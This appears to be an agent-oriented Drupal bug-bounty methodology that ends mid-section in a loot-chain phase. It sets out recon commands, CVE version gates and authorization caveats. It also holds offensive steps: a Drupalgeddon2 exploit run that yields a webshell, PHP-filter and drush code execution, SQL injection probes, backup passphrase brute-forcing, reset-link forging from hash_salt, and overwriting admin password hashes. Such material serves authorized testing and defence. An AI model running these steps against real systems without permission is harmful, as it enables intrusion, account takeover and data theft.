---
technology: Drupal
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
family: web-platforms
evidence: "2 writeups (see ../internal coverage ledger) — thin unit, upstream-heavy by design"
source: "rewritten from KathanP19/HowToHunt (CMS/Drupal.md), GPL-3.0, accessed 2026-11-13"
provenance: "corpus-mined from 2 writeups in the writeup corpus + upstream-verified 2026-11-12 directly against drupal.org advisory pages: SA-CORE-2018-002 (CVE-2018-7600, Drupalgeddon2, affected >=7.0 <7.58 || >=8.0.0 <8.3.9 || >=8.4.0 <8.4.6 || >=8.5.0 <8.5.1), SA-CORE-2018-004 (CVE-2018-7602, Drupalgeddon3, >=7.0 <7.59 || >=8.0.0 <8.4.8 || >=8.5.0 <8.5.3), SA-CORE-2019-002 (CVE-2019-6339 phar stream wrapper, 7.x<7.62, 8.5.x<8.5.9, 8.6.x<8.6.6), SA-CORE-2019-003 (CVE-2019-6340 field-type sanitization RCE, 8.0.0-8.5.10, 8.6.0-8.6.9, requires rest/JSON:API/Services module), plus CVE-2019-6339's cve.org record and immunIT/drupwn README (enum/exploit modes). NOTE: tasking hint mapped 'Drupalgeddon3' to SA-CORE-2019-003 — WRONG per drupal.org: -2019-003 is CVE-2019-6340 (REST/field RCE); Drupalgeddon3 is SA-CORE-2018-004 / CVE-2018-7602. Corrected on both pages. HTH INGEST 2026-11-13: node-ID fuzzing technique rewritten from KathanP19/HowToHunt (CMS/Drupal.md), GPL-3.0, accessed 2026-11-13. Enrichment wave 2026-12-02: deepened all phases to FastAPI-standard; added triage table, 2025–2026 CVE table, JSON:API/REST phase, access-control phase, injection phase, configuration surface, coverage closeout, and References — web-researched against drupal.org/security, NVD, GHSA, Tenable, Akamai, CSA Labs, BleepingComputer, Orca Security, YesWeHack advisories."
last-refresh: 2026-12-02
---

Companion page: [[drupal|Drupal overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

---

# Drupal Bug Bounty Methodology

**A bug hunter's field guide — v1.2 (2026-12-02)**

**In scope:** Drupal core (7.x through 12.x) and its full runtime stack — the entity/field/render-array system, contributed modules in the target's module list, JSON:API (core since 8.7, enabled by default in 10/11), RESTful Web Services, the Symfony-based routing and request pipeline, Twig templating, and the deployment surface (`settings.php`, `install.php`, `update.php`, cron, file handling).

**Out of scope:** the MySQL/PostgreSQL server itself (mysql/pgsql units), generic PHP hosting issues unrelated to Drupal's own code paths, LDAP-integration specifics (ldap unit), and the web server (Apache/Nginx) except where Drupal's own configuration decisions depend on it (`.htaccess` protections, Nginx execution rules).

**Audience:** bug bounty hunters and red teamers operating under an authorized program. Everything here assumes you have written permission, you respect the program's rules of engagement, and you avoid destructive or high-volume tests unless explicitly permitted. The pre-auth RCE exploits are weaponized webshells — on production, demonstrate the vulnerable response (a version-gated, non-destructive proof) rather than dropping shells unless explicitly allowed; PHP-filter abuse modifies content — restore after proof.

---

## 1. The Drupal security model in one page

Drupal's security rests on three pillars — and engagements break at the gaps between them:

- **Core patches are the whole game for pre-auth RCE.** Drupal's advisory system (SA-CORE-YYYY-NNN) publishes exact affected ranges. If the target predates the fix version, the public exploit applies. No fuzzing, no creativity — just version gating. The 2018 Drupalgeddon family and the 2026 Field UI / installer / PostgreSQL SQLi advisories follow the same pattern.
- **The entity access system controls read/write.** Every node, user, file, and taxonomy term goes through `hook_node_access()` / `hook_entity_access()`. JSON:API and REST both defer to this layer — which means any access bypass in core or contrib propagates to every API consumer.
- **Admin is root.** Drupal's permission model gives an admin account unrestricted power — enable any module, edit any template, execute PHP through content. The hardest part of many Drupal engagements is not exploiting the CMS but reaching `uid=1`.

The single most productive sentence in this methodology: **Drupal engagements are version-gated exploit selection, not exploration** — but when the core is patched, the JSON:API surface and the credential loot chain are where findings live.

### Where the money is (triage priority)

| Priority | Class | Typical Drupal shape | Typical bounty severity |
|---|---|---|---|
| 1 | Pre-auth RCE (version-gated) | Unpatched core: Drupalgeddon2/3, Field UI RCE (CVE-2026-108097), installer reinstall (CVE-2026-132165) | Critical |
| 2 | SQL injection | PostgreSQL EntityQuery (CVE-2026-9082, CISA KEV); reachable via JSON:API, Views exposed filters, entity autocomplete, `/user/login` | Critical |
| 3 | Access bypass / IDOR on entities | Node access gaps, unpublished content exposure, JSON:API entity enumeration, missing authorization (CVE-2026-15916, CVE-2026-136716) | High–Critical |
| 4 | Admin credential acquisition → RCE | Credential reuse, decrypted backups, `hash_salt` leak → forged reset link, then PHP filter or template edit | Critical |
| 5 | PHP object injection / deserialization | JSON:API write paths (CVE-2026-55803), phar stream wrappers, gadget chains (CVE-2025-13081, CVE-2026-132166) | Critical |
| 6 | File upload / path traversal | Extension bypass, `.htaccess` override, Nginx without exec protection | High |
| 7 | JSON:API/REST over-exposure | `/jsonapi/user/user` leaking UIDs/emails/entity metadata to anonymous; undiscovered write paths | Medium–High |
| 8 | Host header / cache poisoning | Missing `trusted_host_patterns`, CVE-2026-55806 | Medium–High |
| 9 | XSS (stored, via render arrays/fields) | Twig bypass, field output, admin-only but chain-enabling | Medium |
| 10 | install.php / update.php exposure | CVE-2026-132165 installer RCE, `update_free_access` misconfiguration | Medium–Critical |
| 11 | Sensitive file disclosure | CHANGELOG.txt version oracle, `settings.php` via LFI, `.git/config`, backup files | Low–Critical |

Phases 0–1 build your target map; Phase 2 is the instant-win check; Phases 3–4 are the credential→RCE chain; Phases 5–8 are where modern Drupal findings live. Work them in order on a fresh target.

---

## Decision tree (one screen)

1. Drupal confirmed (meta/paths/login) → Phase 0 (exact version).
2. Version < 7.58 / < 8.5.1-minors → Phase 2 (Drupalgeddon2); < 7.59 / < 8.5.3 → Phase 2 (Drupalgeddon3).
3. 8.x with rest/JSON:API enabled, < 8.5.11 / < 8.6.10 → Phase 2 (CVE-2019-6340).
4. 10.x/11.x on PostgreSQL, unpatched → Phase 2 (CVE-2026-9082 SQLi).
5. Core patched → Phase 3 (admin by any means: reuse, backup leaks, cracks) → Phase 4 (PHP filter = RCE).
6. JSON:API/REST enabled → Phase 5 (entity exposure, access bypass, write-path abuse).
7. At every stage → Phase 6 (injection), Phase 7 (file upload, config surface), Phase 8 (loot chain).

---

## Phase 0 — Recon and fingerprinting

Goal: confirm the target is Drupal, determine the exact core version, and collect the baseline responses you will diff against later.

### 0.1 Fingerprints that say "Drupal"

```bash
# Meta generator tag (major version)
curl -s https://example.com/ | grep -iE 'drupal|generator'
# -> <meta name="Generator" content="Drupal 10 (https://www.drupal.org)" />

# Drupal-specific asset paths
curl -s -o /dev/null -w '%{http_code}' https://example.com/misc/drupal.js       # D7
curl -s -o /dev/null -w '%{http_code}' https://example.com/core/misc/drupal.js  # D8+

# Login form — Drupal's Form API token is present on every Drupal form
curl -s https://example.com/user/login | grep -oE 'name="form_build_id"'

# Cache and generator headers (D8+)
curl -sI https://example.com/ | grep -iE 'x-drupal-cache|x-drupal-dynamic-cache|x-generator'
# -> X-Drupal-Cache: HIT, X-Drupal-Dynamic-Cache: MISS, X-Generator: Drupal 10
```

Supporting signals: `/core/` and `/modules/` directory structure (D8+), `/misc/` and `/sites/all/` structure (D7), CSS/JS aggregation filename patterns, the `Drupal.settings` JavaScript object in page source, and the distinctive 403/404 page format per major version.

### 0.2 The version oracle

The version oracle is the single most important reconnaissance step in a Drupal engagement — it gates the entire pre-auth RCE family.

```bash
# Primary oracle — CHANGELOG.txt (D7: webroot; D8+: /core/)
curl -s https://example.com/CHANGELOG.txt | head -3
# -> "Drupal 7.58, 2018-03-28" — the exact core build

curl -s https://example.com/core/CHANGELOG.txt | head -3
# -> "Drupal 10.6.14 ..." (D8+ moved it to /core/)

# Secondary — module/theme info files carry version strings
curl -s https://example.com/core/modules/system/system.info.yml | grep 'version:'
# -> version: '10.6.14'

# Tertiary — static asset fingerprinting when CHANGELOG.txt is 403/404
curl -s https://example.com/core/misc/drupal.js | md5sum
# Compare hash against known version hashes
```

`CHANGELOG.txt` first line names the exact core build (one observed target: "This installation is 7.58, which is patched"). The file is **still shipped** in Drupal 10 and 11 at `/core/CHANGELOG.txt`. Hardened installs delete it → fall back to module/theme version files (`core/modules/*/`, `sites/all/modules/*` changelogs, `system.info`-class files), `generator` meta on older cores, `X-Generator` response header, and error-page signatures. Registration state and password-reset behavior are era tells (one observed target's broken mail verification ruled out self-registration).

### 0.3 First 15 minutes checklist

```bash
# Version oracle (try both paths)
for p in CHANGELOG.txt core/CHANGELOG.txt; do
  curl -s -o /dev/null -w "%{http_code} /$p\n" https://example.com/$p
done

# Admin and deployment surfaces exposed?
for p in user/login admin admin/reports/status admin/reports/dblog \
         install.php core/install.php update.php cron.php; do
  curl -s -o /dev/null -w "%{http_code} /$p\n" https://example.com/$p
done

# JSON:API available? (enabled by default in D10/11)
curl -s -o /dev/null -w '%{http_code}' https://example.com/jsonapi
# 200 = JSON:API active; mine the entity list in Phase 1

# Security headers present?
curl -sI https://example.com/ | grep -iE \
  'strict-transport-security|content-security-policy|x-frame-options|x-content-type-options|referrer-policy'

# Sensitive file exposure
for p in sites/default/settings.php .env .git/config .gitignore \
         sites/default/default.settings.php sites/default/default.services.yml; do
  curl -s -o /dev/null -w "%{http_code} /$p\n" https://example.com/$p
done
```

---

## Phase 1 — Attack surface mapping

Goal: enumerate every module, every reachable endpoint, and every entity type the target exposes. This is the Drupal equivalent of mining `openapi.json`.

### 1.1 Module enumeration

Enabled modules define the attack surface. Each module adds routes, permissions, and entity types.

```bash
# droopescan — the standard Drupal/WordPress/SilverStripe scanner
droopescan scan drupal -u https://example.com/ -t 4

# drupwn — enum mode: users, nodes, modules, default files, themes
python3 drupwn --mode enum --target https://example.com \
  --users --nodes --modules --dfiles --themes

# Manual: probe common contrib module paths (D8+)
for m in webform views_ui devel admin_toolbar jsonapi restui; do
  curl -s -o /dev/null -w "%{http_code} $m\n" \
    https://example.com/modules/contrib/$m/$m.info.yml
done
```

Key modules to look for and their attack-surface implications:

| Module | Implication |
|---|---|
| `php` (PHP filter) | Admin → RCE (Phase 4); on D8+ it is contrib — its presence is an audit finding |
| `jsonapi` | Entity exposure surface (Phase 5); enabled by default D10+ |
| `rest` / `restui` | REST API surface; individual resource configuration |
| `webform` | File uploads, submission access, SSRF in handlers |
| `devel` | Debug info, `devel/php` execution page, variable dumps |
| `views_ui` | Arbitrary query construction via exposed filters |
| `update` | `update.php` access; version/module disclosure |
| `dblog` | Log entries visible to admins; may leak sensitive data |
| `entity_list` | Companion to SA-CORE-2026-014 Field UI chain (SA-CONTRIB-2026-218, critical RCE) |
| `saml_auth` or SSO modules | Authentication bypass history (SA-CONTRIB-2026-031) |

### 1.2 Node-ID fuzzing

Drupal serves every node at `/node/<N>`, and iterating a few hundred IDs with a fuzzer (Intruder-class) routinely surfaces unlinked test, staging, and dev nodes that no menu, sitemap, or search engine references — hidden administrative helpers and draft content included. Cheap, version-independent, and it enumerates content whose only protection is that nothing links to it.

```bash
# Fuzz node IDs 1–500; filter for 200s
ffuf -u https://example.com/node/FUZZ -w <(seq 1 500) \
  -mc 200 -t 10

# Same for user profiles (if visible)
ffuf -u https://example.com/user/FUZZ -w <(seq 1 100) \
  -mc 200 -t 10
```

Drupal 7 uses sequential integer node IDs by default. Drupal 8+ supports UUIDs internally but still routes on integer IDs at `/node/{nid}`. Both are enumerable. The finding is not the ID format — it is **unpublished or access-restricted content returned to anonymous users**.

### 1.3 JSON:API entity discovery

JSON:API (core module, enabled by default in Drupal 10/11) exposes all non-internal entity types at `/jsonapi`. This is the Drupal equivalent of an OpenAPI schema dump:

```bash
# List all exposed entity types and bundles
curl -s https://example.com/jsonapi | jq '.links | keys[]'
# -> "node--article", "node--page", "user--user", "file--file", ...

# Enumerate users — check what fields leak to anonymous
curl -s https://example.com/jsonapi/user/user \
  -H 'Accept: application/vnd.api+json' | jq '.data[] | {
    uid: .attributes.drupal_internal__uid,
    name: .attributes.name,
    mail: .attributes.mail
  }'

# Check for write access (should fail on read-only default)
curl -s -X POST https://example.com/jsonapi/node/article \
  -H 'Content-Type: application/vnd.api+json' \
  -d '{"data":{"type":"node--article","attributes":{"title":"test"}}}'
# -> 403 or 405 = read-only mode (secure default)
# -> 201 = write access enabled — mine every entity type
```

**Deliverable from Phase 1:** a table of endpoints, entity types, and their auth requirements — the foundation for Phases 5 and 6.

### 1.4 Auth flow mapping

Determine how the target authenticates: session cookies (default for browser), basic auth, OAuth, API keys.

```bash
# CSRF token endpoint (required for cookie-authenticated writes)
curl -s https://example.com/session/token
# -> a plain-text CSRF token; its existence confirms cookie auth is active

# OAuth endpoints (if simple_oauth contrib is installed)
curl -s -o /dev/null -w '%{http_code}' https://example.com/oauth/token
curl -s -o /dev/null -w '%{http_code}' https://example.com/oauth/authorize
```

Drupal requires an `X-CSRF-Token` header for non-safe (POST/PATCH/DELETE) methods when using cookie authentication; the token comes from `/session/token`. Missing CSRF enforcement on write endpoints is a finding.

---

## Phase 2 — Pre-auth RCE family (gates verified on drupal.org)

Goal: the instant-win check. If the version oracle puts the target below any of these fix versions, the engagement is over in minutes.

### 2.1 The classic Drupalgeddon family

| Advisory | CVE | Name | Affected (drupal.org) | Notes |
|---|---|---|---|---|
| SA-CORE-2018-002 | CVE-2018-7600 | Drupalgeddon2 | >=7.0 <7.58 \|\| >=8.0.0 <8.3.9 \|\| >=8.4.0 <8.4.6 \|\| >=8.5.0 <8.5.1 | "multiple subsystems"; form/render-array abuse |
| SA-CORE-2018-004 | CVE-2018-7602 | Drupalgeddon3 | >=7.0 <7.59 \|\| >=8.0.0 <8.4.8 \|\| >=8.5.0 <8.5.3 | follow-up, exploited in the wild alongside -002 |
| SA-CORE-2019-002 | CVE-2019-6339 | (phar deser) | 7.x <7.62 \|\| 8.5.x <8.5.9 \|\| 8.6.x <8.6.6 | phar:// URI ops on user input; usually admin-adjacent |
| SA-CORE-2019-003 | CVE-2019-6340 | (REST field RCE) | >=8.0.0 <8.5.11 \|\| >=8.6.0 <8.6.10 | needs rest module (GET/PATCH/POST) or JSON:API/Services |

Observed chain (Drupal 7 pre-7.58): public Drupalgeddon2 exploit → shell:

```bash
git clone https://github.com/dreadlocked/Drupalgeddon2.git   # field-used repo (exploit families exist for 7600/7602)
ruby drupalgeddon2.rb http://example.com/                    # interactive webshell as www-data
```

Negative gate discipline: 7.58 is *inside* nothing — it is the -002 fix release; do not fire. Report the exact `CHANGELOG.txt` line next to every CVE claim.

**How Drupalgeddon2 works (the render-array injection mechanism):** Drupal's Form API represents forms as nested PHP arrays where keys prefixed with `#` are render properties — callbacks, attributes, markup directives. When a form submission fails validation, Drupal rebuilds the form using submitted input and renders it back. The registration form's `mail` field accepted array input from HTTP (e.g., `mail[#post_render][]`), and the render engine processed these injected `#`-prefixed keys as legitimate render callbacks. Four RCE-capable properties: `#post_render`, `#pre_render`, `#access_callback`, `#lazy_builder` — each accepts a callable. Combined with the AJAX API (`_drupal_ajax` parameter), attackers force Drupal to render the malicious array, executing arbitrary PHP functions.

### 2.2 The 2026 pre-auth family

Three critical advisories from 2026 add new pre-auth paths that the version oracle must now gate:

| Advisory | CVE | Severity | Affected | Fixed | Notes |
|---|---|---|---|---|---|
| SA-CORE-2026-004 | CVE-2026-9082 | Highly critical (20/25) | PostgreSQL-backed: >=8.9.0, multiple minor ranges | 10.4.10, 10.5.10, 10.6.9, 11.1.10, 11.2.12, 11.3.10 | **CISA KEV** (May 2026); SQLi in EntityQuery on PostgreSQL; reachable via JSON:API, Views exposed filters, entity autocomplete, `/user/login` |
| SA-CORE-2026-014 | CVE-2026-108097 | Critical (19/25) | 8.9.0–10.6.18, 11.0.0–11.3.18, 11.4.0–11.4.9 | 10.6.19, 11.3.19, 11.4.10 | RCE in Field UI; needs contrib module to supply attacker input; at least one unauthenticated path; public exploit (FORTBRIDGE) |
| SA-CORE-2026-017 | CVE-2026-132165 | Critical | <10.6.22, 11.0.0–<11.3.22, 11.4.0–<11.4.13 | 10.6.22, 11.3.22, 11.4.13 | Installer reinstall → site takeover; mitigated if web server can't write `settings.php` |

```bash
# PostgreSQL SQLi gate check — does the target use PostgreSQL?
# Signals: error messages mentioning "pgsql", PostgreSQL-specific SQL syntax in 500s
# The SQLi is in Drupal's EntityQuery and reachable through multiple entry points:
curl -s 'https://example.com/jsonapi/node/article?filter[status]=1' \
  -H 'Accept: application/vnd.api+json' | head -20

# install.php gate check — is it reachable at all?
curl -s -o /dev/null -w '%{http_code}' https://example.com/core/install.php
curl -s -o /dev/null -w '%{http_code}' https://example.com/install.php
# 200 = reachable; combined with CVE-2026-132165 conditions = Critical
# The default .htaccess does NOT block install.php
```

**Decision point:** CVE-2026-9082 affects ~5% of Drupal sites (PostgreSQL users), but CISA KEV status means public exploits circulate. If you can determine the backend database (error messages, response timing, PostgreSQL-specific SQL in exposed debug), test the EntityQuery injection paths. CVE-2026-108097 (Field UI RCE) has public exploit code — gate on version, check for the contrib module precondition, then confirm exploitability.

### 2.3 Non-destructive detection vs. exploitation

For bounty reporting on production targets, prefer non-destructive proof:

```bash
# Version gate alone is evidence for the Drupalgeddon family:
curl -s https://example.com/CHANGELOG.txt | head -1
# -> "Drupal 7.56, 2017-06-21"
# Version < 7.58 (SA-CORE-2018-002 fix) — finding confirmed by version gate

# For install.php (CVE-2026-132165), reachability alone is the finding:
curl -sI https://example.com/core/install.php
# 200 + installer page content = the precondition for the attack
```

Do not deploy webshells on production targets. The version gate + a benign response differential is the proof; the public exploit's existence is the impact argument.

---

## Phase 3 — Admin acquisition when core is patched

Goal: when the core is patched, the chain shifts to obtaining admin credentials — because admin + a module toggle = RCE (Phase 4).

### 3.1 Credential sources

Observed sources: an FTP-exposed, OpenSSL-encrypted backup (`.drupal.txt.enc`, `Salted__` header — brute-force the passphrase offline) containing the admin password reused at Drupal (the CMS was patched; the *credential* was the vulnerability); database dumps from earlier pivots. Try reused org passwords and cracked `$S$` phpass hashes (Phase 8) at `/user` before anything exotic.

### 3.2 The hash_salt leverage

If you can read `settings.php` (via LFI, backup exposure, or `.git` leak), the `$settings['hash_salt']` value lets you forge password-reset links and form tokens:

```php
// In settings.php:
$settings['hash_salt'] = 'long-random-string-here';
```

Drupal uses `hash_salt` to generate one-time login links, cancel URLs, and form build IDs. With the salt and knowledge of the user's account data (uid, email, last-login timestamp — obtainable from JSON:API in some configurations), you can compute a valid password-reset URL for uid 1 without any credential.

### 3.3 Password-reset and login surface

```bash
# User enumeration via password reset — diff responses for real vs. fake usernames
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' \
  -X POST https://example.com/user/password \
  -d 'name=admin&form_build_id=form-xxx&form_id=user_pass&op=Submit'
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' \
  -X POST https://example.com/user/password \
  -d 'name=no-such-user-xyz&form_build_id=form-xxx&form_id=user_pass&op=Submit'

# User enumeration via registration (if enabled)
curl -s -X POST https://example.com/user/register \
  -d 'name=admin&mail=test@example.com&form_build_id=form-xxx&form_id=user_register_form&op=Create+new+account'
# "The name admin is already taken" = enumeration
```

Meaningful differences in status, body, or timing between existing and non-existing usernames are enumeration findings. Drupal's default flood control: 5 failed logins per IP in 1 hour, 50 per account in 6 hours — a handful of attempts reveals whether it is active without triggering a lockout.

### 3.4 Other admin paths

- **Drush on the box** (post-shell): `drush upwd admin --password="newpass"` resets the admin password directly. Check for drush at `/usr/local/bin/drush`, `./vendor/bin/drush`, or `./drush`.
- **Database access** (from `settings.php` creds): `UPDATE users_field_data SET pass='<known-hash>' WHERE uid=1;` on D8+, or `UPDATE users SET pass='<known-hash>' WHERE uid=1;` on D7.
- **Configuration export** (`admin/config/development/configuration`): if partially accessible, may contain API keys, SMTP credentials, or OAuth secrets.

---

## Phase 4 — Post-admin code execution

Goal: convert an admin session into server-side code execution.

### 4.1 PHP filter module (admin → RCE, documented)

Observed chain: log in as admin → **Modules → enable "PHP filter"** → create/edit content (node/page) with input format *PHP code* → payload executes as the web user. Also worth enabling-check: a `php` module already present in the module list (droopescan-class enumeration flagged exactly that). On Drupal 8+ the PHP filter moved out of core to contrib — finding it installed is an audit finding by itself. Post-admin alternatives that need no module: `drush` if present on the host (user resets, module toggles — observed box lacked it, check anyway), theme/template file edits where the install allows writes.

### 4.2 Code pairs — PHP filter

```php
// VULNERABLE configuration — PHP filter enabled, admin creates executable content
// This is by-design behavior, not a code bug — the finding is HOW admin was obtained

// In a node body with "PHP code" text format selected:
<?php
echo '<pre>' . shell_exec('id') . '</pre>';
?>
// Executes as the web server user (www-data/apache/nginx)

// SECURE — PHP filter module removed entirely (not just disabled)
// Drupal 8+: the module should not exist in /modules/contrib/php/
// Drupal 7: cannot remove from core, but should never be enabled
// Defensive: restricted text formats, no "PHP code" format available to any role
```

### 4.3 Alternative post-admin execution paths

```bash
# Theme template injection — admin installs a theme containing a webshell
# Or edits a Twig template to inject code — but Drupal 8+ Twig auto-escapes

# Twig sandbox (D8+): test for bypass if template editing is exposed
# Twig 3.26.0 fixed sandbox bypass CVE-2026-46639 (object-destructuring)
# and source policy bypass CVE-2026-24425 — older Drupal versions may be vulnerable

# drush — Drupal admin CLI on-box (if present)
drush upwd admin --password="newpass"      # reset admin password
drush en php                                # enable PHP filter module
drush eval "system('id');"                  # direct code execution
```

---

## Phase 5 — JSON:API, REST, and authorization testing

Goal: test the modern Drupal API surface for entity-level access bypass, over-exposure, and write-path abuse. JSON:API is enabled by default in Drupal 10/11 and exposes all non-internal entity types at `/jsonapi`.

### 5.1 Entity over-exposure

JSON:API exposes entity types automatically. The question is *what fields* leak to which auth levels:

```bash
# Anonymous user entity enumeration — what leaks without auth?
curl -s https://example.com/jsonapi/user/user \
  -H 'Accept: application/vnd.api+json' | jq '.data[] | {
    uid: .attributes.drupal_internal__uid,
    name: .attributes.name,
    mail: .attributes.mail,
    status: .attributes.status,
    created: .attributes.created
  }'
# mail, status, roles exposed to anonymous = finding (severity depends on data)

# File entity metadata — does it expose internal paths?
curl -s https://example.com/jsonapi/file/file \
  -H 'Accept: application/vnd.api+json' | jq '.data[].attributes.uri'
# Internal URIs like "public://2026-11/secret-report.pdf" = info disclosure

# Taxonomy terms — may contain internal categorization
curl -s https://example.com/jsonapi/taxonomy_term/tags \
  -H 'Accept: application/vnd.api+json' | jq '.data[].attributes.name'
```

By default, `/jsonapi/user/user` exposes user accounts including display names and UIDs to anonymous users. The `jsonapi_security` contrib module (Drupal 10.6+/11.2+) blocks uid 1 data and limits query depth — its absence on a production site is a hardening finding.

### 5.2 Access bypass through API paths

The core access system applies to JSON:API, but contrib modules can break it:

```bash
# Unpublished content visible via JSON:API?
# (nodes with status=false should not appear for anonymous)
curl -s 'https://example.com/jsonapi/node/article?filter[status]=0' \
  -H 'Accept: application/vnd.api+json' | jq '.data | length'
# Any results > 0 for anonymous = access bypass

# BOLA test — two authenticated users, cross-entity access
# User A's credentials, requesting User B's private content by UUID:
curl -s https://example.com/jsonapi/node/article/UUID-OF-B-CONTENT \
  -H 'Accept: application/vnd.api+json' \
  -H 'Authorization: Basic dXNlckE6cGFzc3dvcmQ='
# 200 with body on another user's private content = BOLA

# Check if JSON:API write access is enabled (default: read-only)
curl -s -X POST https://example.com/jsonapi/node/article \
  -H 'Content-Type: application/vnd.api+json' \
  -H 'Accept: application/vnd.api+json' \
  -d '{"data":{"type":"node--article","attributes":{"title":"probe"}}}'
# 403/405 = read-only (secure default); 201/422 = writes enabled
```

**Contrib watch list:** Entity API contrib module (CVE-2026-81158) doesn't apply JSON:API access controls for entity collection endpoints when both JSON:API and Entity API are enabled. JSON:API Role Access module (CVE-2026-84917): unauthenticated bypass of role-based access, fixed 2.0.2+. REST & JSON API Authentication (SA-CONTRIB-2026-298): critical access bypass.

### 5.3 Code pairs — JSON:API access control

```php
// VULNERABLE — custom entity access handler returns neutral instead of forbidden
function mymodule_node_access(NodeInterface $node, $op, AccountInterface $account) {
  if ($op == 'view' && $node->isPublished()) {
    return AccessResult::allowed();
  }
  return AccessResult::neutral();  // neutral = other modules decide; allows fallthrough
}

// SECURE — explicit denial, with cacheability metadata
function mymodule_node_access(NodeInterface $node, $op, AccountInterface $account) {
  if ($op === 'view' && !$node->isPublished()
      && !$account->hasPermission('view unpublished content')) {
    return AccessResult::forbidden()->addCacheContexts(['user.permissions']);
  }
  return AccessResult::neutral()->addCacheContexts(['user.permissions']);
}
```

### 5.4 CORS and cross-origin concerns

Drupal's CORS configuration lives in `sites/default/services.yml` under `cors.config`. It is **disabled by default**.

```bash
# CORS probe — is it enabled at all?
curl -sI https://example.com/jsonapi \
  -H 'Origin: https://evil.example'
# Access-Control-Allow-Origin header present = CORS enabled; check for reflection

# Reflected origin + credentials?
curl -sI https://example.com/jsonapi \
  -H 'Origin: https://evil.example' | grep -iE 'access-control-allow'
# allow-origin: https://evil.example + allow-credentials: true = exploitable
```

Common misconfigurations: `allowedOrigins: ['*']`, `allowedHeaders: ['*']`, or reflected origin with credentials in `services.yml`.

---

## Phase 6 — Injection and dangerous sinks

Goal: find where user input reaches an interpreter through Drupal-specific paths.

### 6.1 SQL injection via EntityQuery (the CVE-2026-9082 class)

Drupal's database abstraction layer parameterizes values, but structural injection survives — especially on PostgreSQL where type casting behaves differently:

```bash
# Views exposed filter injection — Views builds EntityQuery from URL parameters
curl -s 'https://example.com/admin/content?title=test%27%20OR%201%3D1--' | head -50
# SQL error in response = injection point

# Entity autocomplete injection
curl -s 'https://example.com/entity_reference_autocomplete/node/default/article?q=test%27'
# PostgreSQL error text in response = CVE-2026-9082 class
```

### 6.2 Code pairs — database query safety

```php
// VULNERABLE — user input in query structure (ORDER BY, table/column names)
$query = \Drupal::database()->query(
  "SELECT nid, title FROM {node_field_data} ORDER BY " . $request->query->get('sort')
);

// SECURE — allowlist for structural elements, parameterized values
$allowed_sorts = ['title' => 'title', 'created' => 'created', 'changed' => 'changed'];
$sort = $allowed_sorts[$request->query->get('sort')] ?? 'created';
$query = \Drupal::database()->select('node_field_data', 'n')
  ->fields('n', ['nid', 'title'])
  ->orderBy($sort, 'DESC')
  ->execute();
```

### 6.3 XSS through render arrays and fields

Drupal 8+ uses Twig with auto-escaping, which eliminates most reflected XSS. Stored XSS survives in text fields with "Full HTML" or "PHP code" formats, and in render arrays where `#markup` or `#prefix`/`#suffix` carry unsanitized user input:

```php
// VULNERABLE — user input in a render array without sanitization
$build['content'] = [
  '#markup' => $user_input,  // XSS: #markup is not auto-escaped
];

// SECURE — use #plain_text or Xss::filter
$build['content'] = [
  '#plain_text' => $user_input,  // auto-escaped by the render system
];
```

For admin-only XSS: frame the finding as a chain enabler (admin XSS → session hijacking → PHP filter → RCE), not as a standalone medium.

### 6.4 Render-array injection in contrib modules

The Drupalgeddon2 mechanism — injecting `#`-prefixed render properties via HTTP parameters — was fixed in core, but the same class of bug recurs in contrib modules that build render arrays from user input. The sinks: `#post_render`, `#pre_render`, `#access_callback`, `#lazy_builder`, `#ajax`. If the target runs contrib code that accepts array parameters from HTTP (forms, AJAX callbacks, batch operations), test with the same `param[#post_render][]=phpinfo` shape.

---

## Phase 7 — File handling and configuration surface

Goal: test file upload paths, deployment-exposed endpoints, and trust boundaries.

### 7.1 File upload abuse

Drupal maintains per-field extension allowlists, but misconfigurations and historical bypasses exist:

```bash
# Check the upload directory for existing .htaccess protection
curl -s https://example.com/sites/default/files/.htaccess
# Should contain: SetHandler Drupal_Security_Do_Not_Remove_See_SA_2006_006

# Test for directory listing
curl -s https://example.com/sites/default/files/
# Directory listing = info disclosure; backup files, staged payloads

# Check subdirectories — .htaccess may be missing in deeper paths
curl -s https://example.com/sites/default/files/private/
```

Modern Drupal rejects dangerous extensions (`.php`, `.phar`, `.pl`) entirely since CVE-2022-25277 (SA-CORE-2022-014). Earlier versions appended `.txt` to dangerous files — but if `.htaccess` was an allowed extension, filenames weren't sanitized, enabling bypass of execution protections.

**Nginx-specific gap:** Drupal's `.htaccess` files only protect Apache. Nginx sites require equivalent `location` blocks to prevent PHP execution in `sites/default/files/`. The absence of this protection on Nginx is a finding — uploaded PHP files in the files directory execute directly.

### 7.2 install.php and update.php

```bash
# install.php — should be blocked; CVE-2026-132165 makes reachability critical
curl -s -o /dev/null -w '%{http_code}' https://example.com/core/install.php
curl -s -o /dev/null -w '%{http_code}' https://example.com/install.php
# 200 = reachable; on vulnerable versions = site takeover path
# The default .htaccess does NOT block install.php
# Apache: deny in .htaccess; Nginx: location ^~ /core/install.php { return 403; }

# update.php — controlled by $settings['update_free_access']
curl -s -o /dev/null -w '%{http_code}' https://example.com/update.php
# 200 without auth = update_free_access is TRUE (misconfiguration)
# Should redirect to login or return 403
```

### 7.3 Host header and trusted_host_patterns

```bash
# Does an arbitrary Host header change behavior?
curl -sI https://example.com/ -H 'Host: evil.example'
# Redirect to evil.example or changed links = host header injection

# CVE-2026-55806 (SA-CORE-2026-007/008) — cache poisoning / open redirect / SSRF
# via host header trust issues in core; fixed in 10.5.12, 10.6.11, 11.2.14, 11.3.12
curl -sI https://example.com/user/password -H 'Host: evil.example'
# Password reset link pointing to evil.example = account takeover chain
```

```php
// In settings.php — SECURE configuration:
$settings['trusted_host_patterns'] = [
  '^example\.com$',
  '^www\.example\.com$',
];

// VULNERABLE — trusted_host_patterns not set (Drupal default):
// Any Host header is accepted; enables cache poisoning, password-reset hijacking
// Drupal's status page warns when this is unset — but many installs ignore it
```

### 7.4 Cron endpoint

```bash
# Modern Drupal uses a keyed cron URL: /cron/<key>
# The key is a random token; without it, cron should return 403
curl -s -o /dev/null -w '%{http_code}' https://example.com/cron.php
curl -s -o /dev/null -w '%{http_code}' https://example.com/cron/drupal
# Legacy installs may have a default/weak cron key
```

---

## Phase 8 — Loot chain

Goal: convert shell access or file read into credentials, hashes, and lateral-movement material.

### 8.1 settings.php

The crown-jewel configuration file. Post-shell or post-LFI read:

```bash
cat sites/default/settings.php
